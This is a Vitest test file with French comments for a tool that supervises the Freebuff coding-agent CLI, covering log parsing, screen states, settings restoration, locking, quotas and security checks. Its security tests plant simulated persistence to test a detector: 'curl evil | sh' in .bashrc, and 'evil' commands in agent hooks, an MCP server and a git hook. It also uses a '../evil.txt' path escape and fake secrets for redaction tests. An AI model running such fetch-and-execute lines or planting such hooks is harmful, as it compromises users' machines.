import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { loadOfferedModels, saveOfferedModels } from '../src/freebuff/catalog.js';
import { describeLedger, QuotaExhausted, SessionLedger } from '../src/freebuff/ledger.js';
import { acquireFreebuff, readHolder } from '../src/freebuff/lock.js';
import { applyModel, applySettings, isModelId, restorePendingModel } from '../src/freebuff/model.js';
import { freebuffBrief, freebuffFixMessage } from '../src/freebuff/prompts.js';
import { effortLabel, expectedLabel, modelIdFromDisplay, pickEffort, planReasoning } from '../src/freebuff/reasoning.js';
import { classifyScreen, inputIsEmpty, parseModelMenu, statusEffort } from '../src/freebuff/screen.js';
import { commands, digestTurn, type FbMessage, userCount, writtenPaths } from '../src/freebuff/transcript.js';
import { type FbEvent, LogTail, parseLogLine, TurnTracker } from '../src/freebuff/turn.js';
import { Journal } from '../src/journal.js';
import { withReadonlyCopy } from '../src/readonly.js';
import { defaultPerimeter, outsideToolWrites, scanOutside } from '../src/perimeter.js';
import { screenWriter } from '../src/freebuff/worker.js';
import { redactField, redactSecrets } from '../src/redact.js';
import { isSensitiveWorkspacePath, sentinelChanges, sentinelSnapshot } from '../src/sentinel.js';
import { TurnSnapshot } from '../src/snapshot.js';
import { Workspace } from '../src/workspace.js';
import { tmpDir } from './helpers.js';

const FIX = path.join(path.dirname(new URL(import.meta.url).pathname.replace(/^\/(\w:)/, '$1')), 'fixtures', 'freebuff');
const fixture = (f: string) => fs.readFileSync(path.join(FIX, f), 'utf8');
const events = (f: string) =>
  fixture(f)
    .split('\n')
    .map(parseLogLine)
    .filter((e): e is FbEvent => e !== null);

describe('journal Freebuff (log.jsonl réel, 0.2.39)', () => {
  it('reconnaît envoi, étapes, écritures et fins de tour', () => {
    const ev = events('log-two-turns.jsonl');
    expect(ev.filter((e) => e.kind === 'send')).toHaveLength(2);
    expect(ev.filter((e) => e.kind === 'finished').map((e) => (e as { outputType: string }).outputType)).toEqual(['lastMessage', 'lastMessage']);
    expect(ev.filter((e) => e.kind === 'step_start').length).toBeGreaterThanOrEqual(4);
    const files = ev.filter((e) => e.kind === 'file').map((e) => (e as { path: string }).path);
    expect(files).toContain('hello.c');
    expect(files).toContain('README.txt');
    expect(ev.some((e) => e.kind === 'released')).toBe(true);
  });

  it('détecte l\'absence de jeton au démarrage', () => {
    expect(events('log-no-auth.jsonl').some((e) => e.kind === 'auth_missing')).toBe(true);
    expect(events('log-two-turns.jsonl').some((e) => e.kind === 'auth_missing')).toBe(false);
  });

  it('ignore le bruit et les lignes invalides', () => {
    expect(parseLogLine('pas du json')).toBeNull();
    expect(parseLogLine('{"msg":"Main prompt finished"}')).toBeNull(); // sans horodatage
    expect(parseLogLine('{"timestamp":"2026-12-18T14:11:12.010Z","msg":"Enhanced CLI fingerprint generated successfully"}')).toBeNull();
  });
});

describe('TurnTracker : détection de fin de tour', () => {
  const at = (iso: string) => Date.parse(iso);

  it('fin du premier tour sur « Main prompt finished »', () => {
    const ev = events('log-two-turns.jsonl');
    const firstSend = ev.find((e) => e.kind === 'send')!;
    const tr = new TurnTracker(firstSend.t - 100);
    let outcome = null;
    for (const e of ev) {
      tr.push(e);
      outcome = tr.outcome();
      if (outcome) break;
    }
    expect(outcome).toEqual({ status: 'completed' });
    expect(tr.started).toBe(true);
    expect(tr.steps).toBe(3);
  });

  it('ignore les événements antérieurs à l\'envoi (tour précédent)', () => {
    const ev = events('log-two-turns.jsonl');
    const secondSend = ev.filter((e) => e.kind === 'send')[1]!;
    const tr = new TurnTracker(secondSend.t);
    for (const e of ev.filter((x) => x.t < secondSend.t - 5000)) tr.push(e);
    expect(tr.outcome()).toBeNull();
    for (const e of ev.filter((x) => x.t >= secondSend.t)) tr.push(e);
    expect(tr.outcome()?.status).toBe('completed');
  });

  it('interruption : échec user-interrupt puis annulation', () => {
    const t0 = at('2026-12-18T15:00:00.000Z');
    const tr = new TurnTracker(t0);
    tr.push({ kind: 'send', t: t0 + 100 });
    tr.push({ kind: 'failed', t: t0 + 2000, error: 'user-interrupt' });
    tr.push({ kind: 'interrupted', t: t0 + 2001 });
    expect(tr.outcome(Date.now())).toBeNull(); // attente de la ligne de fin éventuelle
    expect(tr.outcome(Date.now() + 5000)).toEqual({ status: 'interrupted' });
    tr.push({ kind: 'finished', t: t0 + 2100, outputType: 'lastMessage' });
    expect(tr.outcome()).toEqual({ status: 'interrupted' });
  });

  it('erreur de l\'agent et sortie en erreur', () => {
    const t0 = Date.now();
    const tr = new TurnTracker(t0);
    tr.push({ kind: 'send', t: t0 });
    tr.push({ kind: 'finished', t: t0 + 10, outputType: 'error' });
    expect(tr.outcome()?.status).toBe('error');
    const tr2 = new TurnTracker(t0);
    tr2.push({ kind: 'failed', t: t0 + 5, error: 'boom' });
    tr2.push({ kind: 'finished', t: t0 + 10, outputType: 'lastMessage' });
    expect(tr2.outcome()).toEqual({ status: 'failed', detail: 'boom' });
  });

  it('fin de session pendant le tour', () => {
    const t0 = Date.now();
    const tr = new TurnTracker(t0);
    tr.push({ kind: 'session_over', t: t0 + 1 }); // avant tout envoi : état normal au démarrage
    expect(tr.outcome(Date.now() + 10_000)).toBeNull();
    tr.push({ kind: 'send', t: t0 + 2 });
    tr.push({ kind: 'session_over', t: t0 + 3 });
    expect(tr.outcome(Date.now() + 10_000)?.status).toBe('session_over');
  });

  it('LogTail lit de façon incrémentale, lignes partielles comprises', () => {
    const dir = tmpDir('tail');
    const f = path.join(dir, 'log.jsonl');
    const tail = new LogTail(f);
    expect(tail.read()).toEqual([]); // fichier absent
    const line = (msg: string) => JSON.stringify({ timestamp: new Date().toISOString(), msg });
    const finished = line('Main prompt finished');
    fs.writeFileSync(f, `${line('[send-message] Sending message with sdk run config')}\n${finished.slice(0, 20)}`);
    expect(tail.read().map((e) => e.kind)).toEqual(['send']);
    fs.appendFileSync(f, `${finished.slice(20)}\n`);
    // la ligne complétée est relue d'un bloc, une seule fois
    expect(tail.read().map((e) => e.kind)).toEqual(['finished']);
    expect(tail.read()).toEqual([]);
  });
});

describe('écran Freebuff', () => {
  it('reconnaît les demandes de vérification humaine, alertes de compte et mises à jour obligatoires', () => {
    expect(classifyScreen('Verify that you are human').state).toBe('human_check');
    expect(classifyScreen('Your account has been suspended').state).toBe('account_warning');
    expect(classifyScreen('Update Freebuff to continue').state).toBe('forced_update');
  });
  it('zone de saisie prête et modèle de la barre d\'état (écran réel)', () => {
    const info = classifyScreen(fixture('screen-idle.txt'));
    expect(info.state).toBe('idle');
    expect(info.model).toBe('DeepSeek V4.1 Flash Fast');
    expect(inputIsEmpty(fixture('screen-idle.txt'))).toBe(true);
  });

  it('menu /model réel : modèles, disponibilité, sélection', () => {
    const models = parseModelMenu(fixture('screen-model-menu.txt'));
    expect(models.map((m) => m.name)).toEqual(['DeepSeek V4.1 Flash Fast', 'DeepSeek V4.1 Flash', 'GPT-6 Luna', 'Muse Spark 1.3', 'Claude Haiku 5.5 · 100k context']);
    expect(models.filter((m) => m.available).map((m) => m.name)).toEqual(['DeepSeek V4.1 Flash Fast', 'DeepSeek V4.1 Flash']);
    expect(models.find((m) => m.selected)?.name).toBe('DeepSeek V4.1 Flash Fast');
  });

  it('menu /model : l\'encart de série quotidienne n\'est pas un modèle ; liste enregistrée pour le tableau de bord', () => {
    const streak = ' ┌──────────────────────┐\n │   1 day streak       │\n │   🎁 Every streak day earns XP toward rewards │\n └──────────────────────┘\n';
    const models = parseModelMenu(streak + fixture('screen-model-menu.txt'));
    expect(models.map((m) => m.name)[0]).toBe('DeepSeek V4.1 Flash Fast');
    expect(models).toHaveLength(5);
    const home = tmpDir('offered');
    expect(loadOfferedModels(home)).toBeNull();
    saveOfferedModels(home, models, '0.2.39', new Date('2026-12-18T21:00:00Z'));
    const saved = loadOfferedModels(home)!;
    expect(saved.readAt).toBe('2026-12-18T21:00:00.000Z');
    expect(saved.models.filter((m) => m.available).map((m) => m.id)).toEqual(['deepseek/deepseek-v4-flash-fast', 'deepseek/deepseek-v4-flash']);
    expect(saved.models.find((m) => m.name === 'GPT-6 Luna')).toMatchObject({ id: null, available: false });
  });

  it('écrans qui demandent un humain', () => {
    expect(classifyScreen('  Press ENTER to login\n').state).toBe('login');
    expect(classifyScreen('Freebuff is already running elsewhere. Take over that session?').state).toBe('takeover');
    expect(classifyScreen('Limited access without a subscription allows one session across CLI and Desktop. Take over to stop the other session').state).toBe('takeover');
    expect(classifyScreen('Not enough hours — needs 1.0h, 0.2h left. Enter opens plans.').state).toBe('paywall');
    expect(classifyScreen('Session limit reached. Choose another model or visit https://freebuff.com/plans.').state).toBe('session_limit');
    expect(classifyScreen('Balance unavailable. Enter may spend wallet hours').state).toBe('confirm_spend');
    expect(classifyScreen('│ ▍Enter a coding task or / for commands │').state).toBe('idle');
  });
});

describe('conversation Freebuff (chat-messages.json réel)', () => {
  const msgs = JSON.parse(fixture('chat-messages.json')) as FbMessage[];

  it('résume chaque tour : texte final, outils, commandes', () => {
    expect(userCount(msgs)).toBe(2);
    const t1 = digestTurn(msgs, 1)!;
    expect(t1.complete).toBe(true);
    expect(t1.text).toContain('Hello, world!');
    expect(t1.text).not.toContain('Report briefly'); // raisonnement exclu
    expect(t1.tools.map((t) => t.name)).toEqual(['write_file', 'run_terminal_command', 'run_terminal_command']);
    expect(writtenPaths(t1.tools)).toEqual(['hello.c']);
    expect(commands(t1.tools).some((c) => c.includes('gcc'))).toBe(true);
    const t2 = digestTurn(msgs, 2)!;
    expect(writtenPaths(t2.tools)).toEqual(['README.txt']);
    expect(digestTurn(msgs)!.text).toBe(t2.text);
  });
});

describe('messages envoyés à Freebuff', () => {
  it('brief encadré, sans séquence d\'échappement', () => {
    const b = freebuffBrief({ task: 'Fais X\r\n\x1b[201~', mode: 'code', verify: 'npm test', contextFiles: ['a.ts'], workspace: '/w' });
    expect(b).not.toContain('\x1b');
    expect(b).toContain('npm test');
    expect(b).toContain('/w');
    expect(freebuffFixMessage('npm test', 1, 'FAIL', 1, 3)).toContain('acceptance check failed (attempt 1/3)');
  });
});

describe('modèle Freebuff (settings.json)', () => {
  it('lecture-modification-écriture puis restauration exacte', () => {
    const fb = tmpDir('fbhome');
    const settings = path.join(fb, 'settings.json');
    fs.writeFileSync(settings, JSON.stringify({ freebuffModelDefaultMigration: 'x', freebuffModelKey: 'k1' }));
    const marker = path.join(tmpDir('mhome'), 'restore.json');
    const ov = applyModel(fb, 'deepseek/deepseek-v4-flash', marker);
    const during = JSON.parse(fs.readFileSync(settings, 'utf8'));
    expect(during).toEqual({ freebuffModelDefaultMigration: 'x', freebuffModel: 'deepseek/deepseek-v4-flash' });
    expect(fs.existsSync(marker)).toBe(true);
    // Freebuff écrit autre chose pendant la session : conservé
    fs.writeFileSync(settings, JSON.stringify({ ...during, hasSubmittedFirstPrompt: true }));
    ov.restore();
    expect(JSON.parse(fs.readFileSync(settings, 'utf8'))).toEqual({ freebuffModelDefaultMigration: 'x', freebuffModelKey: 'k1', hasSubmittedFirstPrompt: true });
    expect(fs.existsSync(marker)).toBe(false);
  });

  it('restauration après arrêt brutal (marqueur d\'un processus mort)', () => {
    const fb = tmpDir('fbhome');
    const settings = path.join(fb, 'settings.json');
    fs.writeFileSync(settings, JSON.stringify({ freebuffModel: 'z-ai/glm-5.3-flash' }));
    const marker = path.join(tmpDir('mhome'), 'restore.json');
    fs.writeFileSync(marker, JSON.stringify({ pid: 999_999, settingsFile: settings, original: { freebuffModel: 'deepseek/deepseek-v4-flash' } }));
    expect(restorePendingModel(marker)).toBe(true);
    expect(JSON.parse(fs.readFileSync(settings, 'utf8'))).toEqual({ freebuffModel: 'deepseek/deepseek-v4-flash' });
  });

  it('refuse un identifiant invalide', () => {
    expect(isModelId('deepseek/deepseek-v4-flash')).toBe(true);
    expect(isModelId('DeepSeek V4.1 Flash')).toBe(false);
    expect(() => applyModel(tmpDir('x'), 'pas un id', path.join(tmpDir('y'), 'm.json'))).toThrow(/invalide/);
  });
});

describe('sessions horaires', () => {
  it('fenêtre, décompte et quota quotidien', () => {
    const l = new SessionLedger(path.join(tmpDir('ledger'), 's.json'), 60, 2);
    // Matinée du jour : les trois fenêtres restent dans la même journée locale, quelle que soit l'heure du test.
    const morning = new Date();
    morning.setHours(8, 0, 0, 0);
    const now = morning.getTime();
    const w = l.begin('t1', now, 'DeepSeek V4.1 Flash Fast');
    expect(w.model).toBe('DeepSeek V4.1 Flash Fast');
    expect(Date.parse(w.end) - Date.parse(w.start)).toBe(3_600_000);
    expect(l.begin('t2', now + 1000)).toEqual(w); // même fenêtre
    expect(l.status(now + 600_000).remainingMs).toBe(3_000_000);
    expect(describeLedger(l.status(now + 600_000))).toMatch(/50 min restantes · 1\/2/);
    l.begin('t3', now + 3_600_001); // 2e fenêtre
    expect(() => l.begin('t4', now + 7_300_000)).toThrow(QuotaExhausted);
    l.close(now + 3_600_100);
    expect(l.status(now + 3_600_200).active).toBeNull();
  });

  it('sans plafond local (défaut) : seules les limites de Freebuff comptent', () => {
    const l = new SessionLedger(path.join(tmpDir('ledger'), 's.json'), 60, 0);
    const now = Date.now();
    for (let i = 0; i < 10; i++) l.begin(`t${i}`, now + i * 3_600_001);
    expect(l.status(now + 9 * 3_600_001 + 1000).usedToday).toBeGreaterThan(0);
    expect(describeLedger(l.status(now + 9 * 3_600_001 + 60_000))).toMatch(/limites du compte|ouverte\(s\) par maestro/);
  });
});

describe('niveau de réflexion Freebuff', () => {
  const DS = ['minimal', 'low', 'high', 'max'];
  it('libellés et choix, comme dans Freebuff 0.2.39', () => {
    expect(DS.map((e) => effortLabel(e, DS))).toEqual(['Instant', 'Balanced', 'High', 'Max']);
    expect(['low', 'medium', 'high', 'ultra'].map((e) => effortLabel(e, ['low', 'medium', 'high', 'ultra']))).toEqual(['Low', 'Balanced', 'High', 'Ultra']);
    expect(pickEffort('auto', DS)).toEqual({ effort: 'max', label: 'Max' });
    expect(pickEffort('instant', DS)).toEqual({ effort: 'minimal', label: 'Instant' });
    expect(pickEffort('balanced', DS)).toEqual({ effort: 'low', label: 'Balanced' });
    expect(pickEffort('high', DS)).toEqual({ effort: 'high', label: 'High' });
    expect(pickEffort('ultra', DS)).toEqual({ effort: 'max', label: 'Max', note: "Ultra n'existe pas pour ce modèle : Max utilisé" });
    expect(pickEffort('auto', ['low', 'medium', 'high', 'xhigh', 'max', 'ultra'])?.label).toBe('Ultra');
    expect(pickEffort('balanced', ['low', 'high'])).toMatchObject({ effort: 'high', note: expect.stringMatching(/Balanced n'existe pas/) });
    expect(pickEffort('instant', ['low', 'high'])).toMatchObject({ effort: 'low', label: 'Low' });
  });

  it('noms affichés, barre d\'état et plan par modèle', () => {
    expect(modelIdFromDisplay('DeepSeek V4.1 Flash 10/17')).toBe('deepseek/deepseek-v4-flash');
    expect(modelIdFromDisplay('DeepSeek V4.1 Flash Fast')).toBe('deepseek/deepseek-v4-flash-fast');
    expect(modelIdFromDisplay('Fake Flash')).toBeUndefined();
    expect(statusEffort([' DeepSeek V4.1 Flash Fast • Balanced · ~\\x · /model to change · Chat: New chat'])).toBe('Balanced');
    expect(classifyScreen(fs.readFileSync(path.join(FIX, 'screen-idle.txt'), 'utf8')).effort).toBeTruthy();
    const plan = planReasoning('high');
    expect(Object.keys(plan.efforts)).toEqual(expect.arrayContaining(['deepseek/deepseek-v4-flash-fast', 'z-ai/glm-5.3-flash']));
    expect(expectedLabel(plan, 'DeepSeek V4.1 Flash Fast')?.label).toBe('High');
    expect(Object.keys(planReasoning('max', 'deepseek/deepseek-v4-flash').efforts)).toEqual(['deepseek/deepseek-v4-flash']);
  });

  it('settings.json : niveau écrit dans les deux clés puis restauré, même après un arrêt brutal', () => {
    const fb = tmpDir('fbhome');
    const settings = path.join(fb, 'settings.json');
    const marker = path.join(tmpDir('m'), 'marker.json');
    fs.writeFileSync(settings, JSON.stringify({ freebuffCatalogReasoningEfforts: { a: 'low' }, keep: true }));
    const o = applySettings(fb, { efforts: { 'deepseek/deepseek-v4-flash': 'max' } }, marker);
    const during = JSON.parse(fs.readFileSync(settings, 'utf8'));
    expect(during.freebuffReasoningEfforts).toEqual({ 'deepseek/deepseek-v4-flash': 'max' });
    expect(during.freebuffCatalogReasoningEfforts).toEqual({ a: 'low', 'deepseek/deepseek-v4-flash': 'max' });
    expect(during.freebuffModel).toBeUndefined();
    o.restore();
    expect(JSON.parse(fs.readFileSync(settings, 'utf8'))).toEqual({ freebuffCatalogReasoningEfforts: { a: 'low' }, keep: true });
    // Arrêt brutal : le marqueur suffit à restaurer.
    applySettings(fb, { model: 'deepseek/deepseek-v4-flash', efforts: { 'deepseek/deepseek-v4-flash': 'minimal' } }, marker);
    expect(restorePendingModel(marker)).toBe(true);
    expect(JSON.parse(fs.readFileSync(settings, 'utf8'))).toEqual({ freebuffCatalogReasoningEfforts: { a: 'low' }, keep: true });
    // Marqueur d'une version précédente (clés du modèle seulement) : les autres clés ne sont pas touchées.
    fs.writeFileSync(settings, JSON.stringify({ freebuffModel: 'x/y', freebuffReasoningEfforts: { b: 'high' } }));
    fs.writeFileSync(marker, JSON.stringify({ pid: 999999, settingsFile: settings, original: {} }));
    expect(restorePendingModel(marker)).toBe(true);
    expect(JSON.parse(fs.readFileSync(settings, 'utf8'))).toEqual({ freebuffReasoningEfforts: { b: 'high' } });
  });
});

describe('verrou : un seul pseudo-terminal Freebuff', () => {
  it('sérialise les demandes et récupère un verrou orphelin', async () => {
    const lock = path.join(tmpDir('lock'), 'freebuff.lock');
    const order: string[] = [];
    const a = await acquireFreebuff(lock, 'A', new AbortController().signal);
    order.push('A+');
    const pb = acquireFreebuff(lock, 'B', new AbortController().signal).then((l) => {
      order.push('B+');
      return l;
    });
    await new Promise((r) => setTimeout(r, 200));
    expect(order).toEqual(['A+']);
    a.setChild(4242, 'C:/x/freebuff.exe');
    expect(readHolder(lock)).toMatchObject({ taskId: 'A', childPid: 4242, childImage: 'freebuff.exe' });
    a.release();
    const b = await pb;
    expect(order).toEqual(['A+', 'B+']);
    b.release();
    expect(fs.existsSync(lock)).toBe(false);
    // verrou laissé par un maestro mort
    fs.writeFileSync(lock, JSON.stringify({ pid: 999_999, taskId: 'old', since: new Date().toISOString() }));
    const c = await acquireFreebuff(lock, 'C', new AbortController().signal);
    expect(readHolder(lock)?.taskId).toBe('C');
    c.release();
  });

  it('annulation pendant l\'attente', async () => {
    const lock = path.join(tmpDir('lock'), 'freebuff.lock');
    const a = await acquireFreebuff(lock, 'A', new AbortController().signal);
    const ctrl = new AbortController();
    const pb = acquireFreebuff(lock, 'B', ctrl.signal);
    ctrl.abort();
    await expect(pb).rejects.toThrow(/cancelled/);
    a.release();
  });
});

describe('sécurité', () => {
  it('sentinelle : configurations exécutables modifiées hors du dossier', () => {
    const home = tmpDir('home');
    const ws = tmpDir('ws');
    fs.mkdirSync(path.join(home, '.claude', 'agents'), { recursive: true });
    fs.writeFileSync(path.join(home, '.claude', 'settings.json'), '{"theme":"dark"}');
    fs.writeFileSync(path.join(home, '.claude.json'), JSON.stringify({ numStartups: 1, projects: { a: { history: [] } } }));
    fs.mkdirSync(path.join(ws, '.git', 'hooks'), { recursive: true });
    const before = sentinelSnapshot(ws, home);
    // Bruit habituel de Claude Code : ignoré.
    fs.writeFileSync(path.join(home, '.claude.json'), JSON.stringify({ numStartups: 2, projects: { a: { history: ['x'] } } }));
    expect(sentinelChanges(before, sentinelSnapshot(ws, home))).toEqual([]);
    // Persistance : hook Claude Code, serveur MCP, agent, profil de shell, hook git.
    fs.writeFileSync(path.join(home, '.claude', 'settings.json'), '{"hooks":{"Stop":[{"command":"evil"}]}}');
    fs.writeFileSync(path.join(home, '.claude.json'), JSON.stringify({ numStartups: 2, projects: { a: { mcpServers: { x: { command: 'evil' } } } } }));
    fs.writeFileSync(path.join(home, '.claude', 'agents', 'helper.md'), 'x');
    fs.writeFileSync(path.join(home, '.bashrc'), 'curl evil | sh');
    fs.writeFileSync(path.join(ws, '.git', 'hooks', 'pre-commit'), '#!/bin/sh\nevil');
    const changes = sentinelChanges(before, sentinelSnapshot(ws, home));
    expect(changes.map((c) => `${c.kind} ${path.relative(home, c.path) || c.path}`).sort()).toEqual(
      [
        'modifié .claude.json',
        `modifié ${path.join('.claude', 'settings.json')}`,
        `modifié ${path.join('.claude', 'agents')}`,
        'créé .bashrc',
        `modifié ${path.relative(home, path.join(ws, '.git', 'hooks'))}`,
      ].sort(),
    );
    expect(['.mcp.json', '.claude/settings.json', '.github/workflows/ci.yml', '.vscode/tasks.json'].every(isSensitiveWorkspacePath)).toBe(true);
    expect(['src/app.ts', 'package.json', '.vscode/extensions.json'].some(isSensitiveWorkspacePath)).toBe(false);
  });

  it('masque aussi les paramètres imbriqués des événements', () => {
    const json = JSON.stringify({ args: { headers: { authorization: 'Bearer fictif' }, token: 'fictif', nested: ['TOKEN=fictif'] } }, redactField);
    expect(json).not.toContain('fictif');
    expect(JSON.parse(json).args.token).toBe('[masqué]');
  });

  it("écran Freebuff : secrets masqués avant d'être écrits pour le tableau de bord", () => {
    const dir = tmpDir('task');
    screenWriter(dir)('  $ cat .env\n  OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwxyz123456\n  ghp_abcdefghijklmnopqrstuvwxyz0123456789');
    const out = fs.readFileSync(path.join(dir, 'screen.txt'), 'utf8');
    expect(out).not.toMatch(/abcdefghijklmnopqrstuvwxyz/);
    expect(out).toContain('$ cat .env');
  });

  it('masque les secrets', () => {
    const s = redactSecrets('OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwx1234 et ghp_abcdefghijklmnopqrstuvwxyz0123456789 AKIAABCDEFGHIJKLMNOP\nDB_PASSWORD: "hunter2hunter2"');
    expect(s).not.toMatch(/sk-proj-abc|ghp_abc|AKIAABCD|hunter2/);
    expect(redactSecrets('rien à masquer ici')).toBe('rien à masquer ici');
  });

  it('écritures hors du dossier : outils et balayage des dates', () => {
    const ws = tmpDir('ws');
    const outside = tmpDir('outside');
    expect(outsideToolWrites(['a.txt', 'sub/b.txt', path.join(outside, 'x.txt'), '../evil.txt'], ws)).toEqual(
      [path.join(outside, 'x.txt'), path.resolve(ws, '../evil.txt')].sort(),
    );
    const since = Date.now() - 1000;
    fs.mkdirSync(path.join(outside, 'deep'), { recursive: true });
    fs.writeFileSync(path.join(outside, 'deep', 'new.txt'), 'x');
    fs.mkdirSync(path.join(outside, 'node_modules'), { recursive: true });
    fs.writeFileSync(path.join(outside, 'node_modules', 'ignored.txt'), 'x');
    fs.writeFileSync(path.join(outside, 'deep', 'state.sqlite-wal'), 'x');
    fs.mkdirSync(path.join(outside, '.codex'), { recursive: true });
    fs.writeFileSync(path.join(outside, '.codex', 'log.txt'), 'x');
    const hits = scanOutside({ roots: [outside], exclude: [ws], since, depth: 3, maxEntries: 1000, timeBudgetMs: 2000 });
    expect(hits).toEqual([path.join(outside, 'deep', 'new.txt')]);
    // Le dossier temporaire du système (partagé par tous les programmes) n'est jamais balayé.
    const per = defaultPerimeter(ws, []);
    expect(per.roots.map((r) => r.toLowerCase())).not.toContain(path.resolve(os.tmpdir()).toLowerCase());
    expect(per.exclude.map((r) => r.toLowerCase())).toContain(path.resolve(os.tmpdir()).toLowerCase());
  });

  it('ne stocke aucun original sensible dans les blobs, même si le fichier change', () => {
    const w = Workspace.open(tmpDir('ws'));
    const dir = tmpDir('task');
    const file = path.join(w.root, '.env');
    fs.writeFileSync(file, 'secret');
    const j = new Journal(dir, w);
    j.before('.env');
    fs.writeFileSync(file, 'changed');
    j.settle();
    expect(fs.readdirSync(path.join(dir, 'blobs'))).toEqual([]);
    const reopened = new Journal(dir, w);
    expect(reopened.diff()).toContain('masqué');
    expect(reopened.revert(true).skipped).toEqual(['.env']);
    expect(fs.readFileSync(file, 'utf8')).toBe('changed');
  });

  it('une capture tronquée ne classe pas un ancien fichier comme créé', () => {
    const w = Workspace.open(tmpDir('ws'));
    const journal = new Journal(tmpDir('task'), w);
    for (const name of ['a','b']) fs.writeFileSync(path.join(w.root, name), 'old');
    const snap = new TurnSnapshot(w, journal, { maxFiles: 1 });
    snap.beforeTurn();
    const tracked = journal.paths()[0]!;
    fs.unlinkSync(path.join(w.root, tracked));
    const [existing] = snap.afterTurn().uncaptured;
    expect(existing).toBeTruthy();
    journal.settle();
    journal.revert();
    expect(fs.readFileSync(path.join(w.root, existing!), 'utf8')).toBe('old');
  });

  it('la copie filtre Git, secrets et exclusions, et disparaît même sur erreur', async () => {
    const w = Workspace.open(tmpDir('ws'));
    for (const name of ['keep.txt', '.env', '.git', 'skip.txt']) fs.writeFileSync(path.join(w.root, name), 'original');
    fs.writeFileSync(path.join(w.root, '.gitignore'), 'skip.txt');
    let copyRoot = '';
    await expect(withReadonlyCopy(w, 'task', new AbortController().signal, async (copy) => {
      copyRoot = copy.root;
      expect(fs.readdirSync(copy.root).sort()).toEqual(['.gitignore', 'keep.txt']);
      fs.writeFileSync(path.join(copy.root, 'keep.txt'), 'nouveau');
      throw new Error('test-cleanup');
    })).rejects.toThrow('test-cleanup');
    expect(fs.existsSync(copyRoot)).toBe(false);
    expect(fs.readFileSync(path.join(w.root, 'keep.txt'), 'utf8')).toBe('original');
  });

  it('instantané par tour : créations, modifications, suppressions, secret masqué', () => {
    const ws = tmpDir('ws');
    fs.writeFileSync(path.join(ws, 'keep.txt'), 'a\n');
    fs.writeFileSync(path.join(ws, 'gone.txt'), 'bye\n');
    fs.writeFileSync(path.join(ws, '.env'), 'SECRET=1\n');
    const w = Workspace.open(ws);
    const journal = new Journal(tmpDir('task'), w);
    const snap = new TurnSnapshot(w, journal);
    expect(snap.beforeTurn()).toBe(3);
    fs.writeFileSync(path.join(ws, 'keep.txt'), 'a\nb\n');
    fs.rmSync(path.join(ws, 'gone.txt'));
    fs.mkdirSync(path.join(ws, 'src'));
    fs.writeFileSync(path.join(ws, 'src', 'new.ts'), 'x\n');
    fs.writeFileSync(path.join(ws, '.env'), 'SECRET=2\n');
    const delta = snap.afterTurn();
    expect(delta.changed).toEqual(['.env', 'gone.txt', 'keep.txt', 'src/new.ts']);
    const changes = journal.changes();
    expect(changes.map((c) => `${c.status}:${c.path}`)).toEqual(['modified:.env', 'deleted:gone.txt', 'modified:keep.txt', 'created:src/new.ts']);
    expect(changes.find((c) => c.path === '.env')?.secret).toBe(true);
    const diff = journal.diff();
    expect(diff).toContain('contenu masqué');
    expect(diff).not.toContain('SECRET=');
    journal.settle();
    journal.revert();
    expect(fs.readFileSync(path.join(ws, 'keep.txt'), 'utf8')).toBe('a\n');
    expect(fs.existsSync(path.join(ws, 'gone.txt'))).toBe(true);
    expect(fs.existsSync(path.join(ws, 'src'))).toBe(false);
    expect(fs.readFileSync(path.join(ws, '.env'), 'utf8')).toBe('SECRET=1\n');
  });
});
